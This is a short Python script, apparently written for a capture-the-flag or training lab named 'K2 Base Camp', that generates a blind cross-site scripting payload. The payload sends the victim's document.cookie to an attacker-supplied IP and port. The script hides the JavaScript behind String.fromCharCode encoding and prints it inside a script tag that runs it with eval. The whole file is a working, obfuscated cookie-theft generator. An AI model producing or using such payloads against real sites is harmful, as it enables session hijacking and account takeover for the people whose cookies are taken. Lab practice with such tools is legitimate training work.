#!/usr/bin/env python3
"""Generate the blind-XSS callback used in K2 Base Camp."""

import argparse


def main() -> None:
    parser = argparse.ArgumentParser()
    parser.add_argument("attacker_ip", help="VPN address reachable from the lab")
    parser.add_argument("port", type=int, nargs="?", default=8000)
    args = parser.parse_args()

    callback = (
        "new Image().src='http://"
        f"{args.attacker_ip}:{args.port}/?c='"
        "+encodeURIComponent(document.cookie)"
    )
    encoded = ",".join(str(ord(character)) for character in callback)
    print(f"<script>eval(String.fromCharCode({encoded}))</script>")


if __name__ == "__main__":
    main()
